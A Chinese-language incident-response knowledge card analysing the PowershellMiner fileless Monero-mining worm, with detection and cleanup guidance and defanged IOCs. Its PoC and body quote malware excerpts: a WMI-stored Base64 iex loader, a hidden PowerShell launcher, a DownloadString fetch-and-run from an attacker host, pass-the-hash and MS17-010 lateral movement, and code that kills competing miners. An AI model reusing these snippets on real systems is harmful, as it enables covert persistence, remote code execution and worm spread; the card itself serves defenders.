---
id: defense-incident-response-powershellminer-wmi-fileless-mining-worm-ttps
title: PowershellMiner 无文件挖矿蠕虫 TTP 速查：info*.ps1 内存驻留（WMI 永久事件订阅每 5600 秒 + root\default:Win32_Services 属性藏 Base64 载荷）→ 门罗币矿池 14444/80 → Mimikatz SMB 爆破 + WMIExec PTH + MS17-010 回退横向 → 杀竞品 3333/5555/7777 端口进程
type: scenario
domain: defense
path: defense/incident-response
technique: powershell-miner-wmi-fileless-mining-worm-ttps
tags:
- defense
- incident-response
- windows
- mining
- malware
- fileless
- wmi
- powershell
- ttps
- lateral-movement
- mimikatz
- wmiexec
- ms17-010
- monero
- ioc
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1472
  verified_at: '2026-12-21T13:58:40+08:00'
  notes: '已对照原文与全部13图核对：PowershellMiner info*.ps1 四模块（挖矿/Mimikatz/WMIExec/MS17-010）、WMI 永久事件订阅 WITHIN 5600（WQL SELECT * FROM __InstanceModificationEvent WITHIN 5600 WHERE TargetInstance ISA ''Win32_PerfFormattedData_PerfOS_System''，Autoruns 条目 DSM Event Logs Consumer/Windows PowerShell）、root\default:Win32_Services 的 command/mon/funs 属性 Base64 与 iex 解码器、$cmdmon 与 WScript.Shell Run 隐藏拉起、OSArchitecture 判断下载 info3/info6、api.php?data= 拉数据、Mimikatz SMB 爆破→WMIExec→MS17-010(eb7/eb8) 回退、5400 秒遍历、互斥锁 MMLOLSacnner 随机 IP 扫描、杀占 :3333/:5555/:7777 端口进程、WmiPrvSE→powershell 87.33% CPU、钱包统计页 Total Paid 3.27968666 XMR 等均与原文一致。按审核要求已把矿池域名/下载源 IP 去活为 [.] 写法、钱包地址改占位（未原样入卡），并同步 staging 草稿 md；矿工/样本名 PowershellMiner、info6.ps1、info3.ps1 保留；卡内无实验室/团队/厂商名（grep 确认）。dedup 核对：summary related 10/new 10，top related 为其他挖矿家族 TTP 卡（RDPMiner、WebCobra、XiaoBa、ZombieBoy、dotidea 等）非同链，dedup_review 成立。原文无 CVE/受影响版本，cve: []、未设 affected_versions 正确。未实机复现。'
url: /docs/defense/incident-response/defense-incident-response-powershellminer-wmi-fileless-mining-worm-ttps/
draft: false
kb_aliases:
- PowershellMiner
- PowershellMiner 无文件挖矿
- 无文件挖矿蠕虫 WMI PowerShell
- info6.ps1
- info3.ps1
- DSM Event Logs Consumer
- root\default:Win32_Services
- 门罗币 WMI 挖矿
- WMI 事件订阅 挖矿木马
---

## 一句话结论

Windows 主机卡顿、powershell.exe 持续高 CPU（实例约 87%）且父进程为 WmiPrvSE.exe 时，可按「Autoruns WMI 页找 `__InstanceModificationEvent WITHIN 5600` 订阅（条目名 DSM Event Logs Consumer）→ powershell 一行命令 iex 读 `root\default:Win32_Services` 类属性 → 内存中的 info6.ps1/info3.ps1 四模块（挖矿、Mimikatz、WMIExec、MS17-010）→ 门罗币矿池 14444/80 外联 → 内网 SMB 爆破 / WMIExec 传递哈希 / MS17-010 回退横向」识别 PowershellMiner 无文件挖矿蠕虫；处置要删 WMI 订阅项、杀 powershell 宿主、隔离断网、封 445、打 MS17-010 补丁并重置弱口令。

## 原理

- **内存驻留载体 info*.ps1**：64 位系统对应 info6.ps1，32 位对应 info3.ps1，是 PowerShell 脚本；被加载后内存中有 4 个模块：挖矿模块、Mimikatz 模块、WMIExec 模块、MS17-010 攻击模块。除 Mimikatz 为二进制程序外，WMIExec 与 MS17-010 攻击体均为 PowerShell 脚本。无本地落地文件，直观表现是“主机卡 + 存在 PowerShell 宿主进程”。
- **WMI + PowerShell 驻留**：模块以服务形式存在（WMI 永久事件订阅），每 5600 秒自动触发一次。过滤器 WQL 为 `SELECT * FROM __InstanceModificationEvent WITHIN 5600 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'`；消费者命令行（Autoruns WMI 页可见，Publisher 为 Windows PowerShell，镜像 `c:\windows\system32\windows\powershell\v1.0\powershell.exe`）为 `powershell.exe "iex([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String(([WmiClass] 'root\default:Win32_Services').Properties['command'].Value)))"`——即从 WMI 自定义类属性读 UTF-16LE Base64 脚本并 iex。
- **挖矿模块**：`if (!$exist -and ($psids.count -le 8))` 才启动（用现存 powershell 进程数限流）；`$cmdmon="powershell -NOP -NonI -W Hidden '$mon = ([WmiClass] 'root\default:Win32_Services').Properties['mon'].Value;$funs = ([WmiClass] 'root\default:Win32_Services').Properties['funs'].Value ;iex ([System.Text.Encoding]::ASCII.GetString([System.Convert]::FromBase64String($funs)));Invoke-Command -ScriptBlock $RemoteScriptBlock -ArgumentList @($mon, $mon, 'Void', 0, '', '')"`，再 `$vbs = New-Object -ComObject WScript.Shell; $vbs.run($cmdmon,0)` 隐藏拉起。内存截取可见矿池（去活写法）：`stratum+tcp://xmr-eu1[.]nanopool[.]org:14444`、`xmr-eu2[.]nanopool[.]org:14444`、`xmr-us-east1[.]nanopool[.]org:14444`、`xmr-us-west1[.]nanopool[.]org:14444`、`xmr-asia1[.]nanopool[.]org:14444`、`mine[.]moneropool[.]com:80`、`xmr[.]mxpool[.]net:80`；币种为门罗币（XMR），内存中可见钱包地址；矿池统计页显示该收款地址 Total Paid 3.27968666 XMR（发稿时）。
- **架构适配与数据更新**：info6.ps1 启动后 `if (!(gET-wmioBjeCT Win32_OperatingSystem).OSArchitecture.contains('64')) { iex (neW-objeCT Net.WebClient).DownloadString("http://$nic/info3.ps1"); return }`——64 位脚本在 32 位系统上会下载 info3.ps1 替换执行，info3.ps1 在 64 位系统上则下载 info6.ps1。Mimikatz 模块还会拉最新数据载荷（配置/字典）：`$se = @('195.22.127[.]157','93.174.93[.]73')` 逐个 test-connection 选可用主机，`$nic=$nic+":8000"`，对每个候选 `$aa` 做 `[System.Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($aa))` 后 `(New-Object Net.WebClient).DownloadString("http://$nic/api.php?data=" + $data)`。
- **横向双保险**：Mimikatz 模块对目的主机做 SMB 爆破获取 NTLMv2；WMIExec 模块以 `$NTLM` 为输入做传递哈希远程执行（`test-ip -ip $ip -creds $a -nic $nic -ntlm $NTLM`）；成功则执行 shellcode，让病原体在目的主机再复制一份并运行；WMIExec 失败则回退 MS17-010：`[PingCastle.Scanners.m17sc]::Scan($ip)` 判断可利用后 `$res = eb7 $ip $sc; if ($res -ne $true) { eb8 $ip $sc }` 两次尝试，成功同样复制运行病原体；每感染一台重复 1-4，形成蠕虫。内网遍历有 5400 秒时间预算（`([Environment]::TickCount-$stime)/1000 -gt 5400` 即 break），跳过本机 IP，`Test-Connection $ip -count 1` 判存活，并用 `$ipsu` / `$il7` 记录已处理目标防重复。
- **外网随机扫描**：`$t=test-connection 9.9.9.9 -Verbose -Count 2; if($t){ ... New-Object System.Threading.Mutex($true, "MMLOLSacnner", [ref] $result); if(!$result){ exit; } while($true){ $ip=[IPAddress]::Parse([String](Get-Random)).IPAddressToString; $vul=[PingCastle.Scanners.m17sc]::Scan($ip); if ($vul) { eb7/eb8 } Start-Sleep 5 } }`——有外网时用命名互斥锁保证单实例，随机挑 IP 扫 445 打 MS17-010。
- **竞品清理**：遍历 netstat 连接行，`if (($line[-3].contains(":3333") -or $line[-3].contains(":5555") -or $line[-3].contains(":7777")) -and $t.contains("ESTABLISHED")) { $evid=$line[-1]; Get-Process -id $evid | stop-process -force }`——把占用 3333/5555/7777 端口（其它牌子挖矿程序常用端口）的进程直接杀掉。

## 触发条件

- Windows 主机（系统含 `c:\windows\system32\windows\powershell\v1.0\powershell.exe` 路径）；WMI 服务可用，攻击者具备管理员/SYSTEM 权限写 WMI 仓库。
- 内网 445 可达且存在 SMB 弱口令或未打 MS17-010 补丁的主机（横向传播面）。
- 主机可外联矿池 14444/80；有外网时随机 IP 扫描循环才启动（以 test-connection 9.9.9.9 判断）。

## 利用步骤

（按原文“攻击顺序”与样本模块整理为恶意行为链。）

1. 宿主加载 info*.ps1（info6.ps1 64 位 / info3.ps1 32 位）到内存，4 个模块同时存在。
2. 挖矿模块启动：经 WMI 类 `root\default:Win32_Services` 的 mon/funs 属性取脚本，WScript.Shell 以隐藏窗口拉起 powershell 持续挖矿（连门罗币矿池 14444/80）。
3. Mimikatz 模块对目的主机做 SMB 爆破，获取 NTLMv2 数据。
4. WMIExec 用 NTLMv2 传递哈希远程执行；成功 → 执行 shellcode 使病原体在目的主机复制一份并运行。
5. WMIExec 失败 → MS17-010 攻击（m17sc 扫描 + eb7/eb8 利用）；成功同样复制运行病原体；每感染一台重复 1-4。
6. 有外网时另起随机 IP 扫描循环（互斥锁 MMLOLSacnner 单实例）。
7. 同步动作：OS 架构不匹配时下载 info3.ps1/info6.ps1 互换；Mimikatz 经 `api.php?data=` 拉取数据；netstat 中 ESTABLISHED 且目的含 :3333/:5555/:7777 的进程直接 Stop-Process。
8. 持久化：WMI 永久事件订阅每 5600 秒触发一次，重新进入第 1 步。

## PoC

```powershell
# WQL 触发器（Autoruns WMI 页可见）
SELECT * FROM __InstanceModificationEvent WITHIN 5600 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'

# 消费者命令（Autoruns WMI 页，条目 DSM Event Logs Consumer / Windows PowerShell）
powershell.exe "iex([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String(([WmiClass] 'root\default:Win32_Services').Properties['command'].Value)))"

# 挖矿启动（原文截图节选）
if (!$exist -and ($psids.count -le 8))
{
    $cmdmon="powershell -NOP -NonI -W Hidden '$mon = ([WmiClass] 'root\default:Win32_Services').Properties['mon'].Value;$funs = ([WmiClass] 'root\default:Win32_Services').Properties['funs'].Value ;iex ([System.Text.Encoding]::ASCII.GetString([System.Convert]::FromBase64String($funs)));Invoke-Command -ScriptBlock $RemoteScriptBlock -ArgumentList @($mon, $mon, 'Void', 0, '', '')""
    $vbs = New-Object -ComObject WScript.Shell
    $vbs.run($cmdmon,0)
}

# 架构适配（info6 在 32 位系统上下载 info3.ps1）
if (!(gET-wmioBjeCT Win32_OperatingSystem).OSArchitecture.contains('64'))
{
    iex (neW-objeCT Net.WebClient).DownloadString("http://$nic/info3.ps1")
    return
}

# 横向：WMIExec 失败则 MS17-010
$re = test-ip -ip $ip -creds $a -nic $nic -ntlm $NTLM
if ($re -eq 1) { $ipsu = $ipsu + " " + $ip }
else {
    $vul=[PingCastle.Scanners.m17sc]::Scan($ip)
    if ($vul -and $il7 -notcontains $ip) {
        $res = eb7 $ip $sc
        if ($res -ne $true) { eb8 $ip $sc }
        $il7 = $il7 + " " + $ip
    }
}

# 竞品矿工查杀
if (($line[-3].contains(":3333") -or $line[-3].contains(":5555") -or $line[-3].contains(":7777")) -and $t.contains("ESTABLISHED"))
{ $evid=$line[-1]; Get-Process -id $evid | stop-process -force }
```

```text
# IOC（域名/IP 已去活，按 [.] 还原；钱包地址以占位代替）
矿池: stratum+tcp://xmr-eu1[.]nanopool[.]org:14444 / xmr-eu2[.]nanopool[.]org:14444 /
      xmr-us-east1[.]nanopool[.]org:14444 / xmr-us-west1[.]nanopool[.]org:14444 /
      xmr-asia1[.]nanopool[.]org:14444 / mine[.]moneropool[.]com:80 / xmr[.]mxpool[.]net:80
下载/数据源: 195.22.127[.]157:8000、93.174.93[.]73:8000（info3.ps1 / info6.ps1、api.php?data=）
WMI: 类 root\default:Win32_Services 属性 command / mon / funs；
     订阅条目名 DSM Event Logs Consumer；
     WQL SELECT * FROM __InstanceModificationEvent WITHIN 5600 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'
互斥锁: MMLOLSacnner
矿池统计页收款地址: <XMR 钱包地址占位，原文完整地址不入库>（Total Paid 3.27968666 XMR，发稿时）
```

## 变体与关联

- 关联卡片：[[pentest-persistence-wmi-permanent-event-subscription]]（WMI 永久事件订阅三件套机制）、[[defense-incident-response-wmi-event-subscription-sysmon-triage-cleanup]]（Sysmon 19/20/21 + Autoruns WMI 页清除）、[[pentest-lateral-movement-mimikatz-sekurlsa-pth-ntlm-session]]、[[pentest-lateral-movement-ms17-010-eternalblue-psexec]]、[[defense-incident-response-windows-xmrig-rdp-bruteforce-triage]]、[[defense-incident-response-linux-miner-competitor-kill-a7-script-ld-preload-known-hosts]]（Linux 侧竞品查杀对照）。
- 本家族拆出的原子手法：[[pentest-persistence-wmi-custom-class-property-base64-payload-loader]]（类属性藏 Base64 载荷）、[[pentest-lateral-movement-worm-mimikatz-smbrute-wmiexec-ms17-010-fallback]]（双保险横向）。
- 对比：ZombieBoy 挖矿蠕虫同样用 EternalBlue/DoublePulsar 传播（见 [[code-analysis-reverse-windows-zombieboy-miner-worm-eternalblue-doublepulsar-chain]]），但载荷链与驻留方式不同；RDPMiner 挖矿蠕虫走 RDP 弱口令（见 [[defense-incident-response-rdpminer-rdp-bruteforce-mining-worm-ttps]]）。
- 变体：win 无文件挖矿同类还有 PowerShell 直接内存加载（-enc/-W Hidden），本家族用 WMI 订阅 + WMI 类属性承载，磁盘无文件、无独立进程。

## 检测与防御

- **进程**：powershell.exe 持续高 CPU（原文实例 87.33%，父进程 WmiPrvSE.exe，其下还挂着 conhost.exe）；同一 WmiPrvSE 下多个 powershell/conhost；命令行含 `-NOP -NonI -W Hidden`、`[WmiClass]`、`root\default:Win32_Services`。
- **WMI 痕迹**：Autoruns → WMI → WMI Database Entries 有 “DSM Event Logs Consumer”（Publisher: Windows PowerShell），WQL 含 `__InstanceModificationEvent WITHIN 5600` 与 `Win32_PerfFormattedData_PerfOS_System`；`Get-WmiObject -Namespace root\default -Class Win32_Services` 可见 command/mon/funs 属性；Sysmon 19/20/21（EventFilter/Consumer/Binding）。
- **网络**：外联 xmr-*[.]nanopool[.]org:14444、mine[.]moneropool[.]com:80、xmr[.]mxpool[.]net:80；主机对 195.22.127[.]157 / 93.174.93[.]73 的 8000 端口；内网同时出现 SMB 爆破与 445 扫描/利用流量；test-connection 9.9.9.9。
- **防御与处置**：尽快隔离中毒机（断网、禁网卡）；关闭潜在终端的 SMB 445 等共享端口与异常外联；用安全感知类产品定位攻击源；Autoruns 选 WMI 删除该订阅项（详细栏可见 `SELECT * FROM __InstanceModificationEvent WITHIN 5600`），再在任务管理器杀掉 PowerShell 宿主进程；打 MS17-010 补丁；重置弱口令；限制 PowerShell/WMI 写入并开启 WMI-Activity/Sysmon WmiEvent 审计。
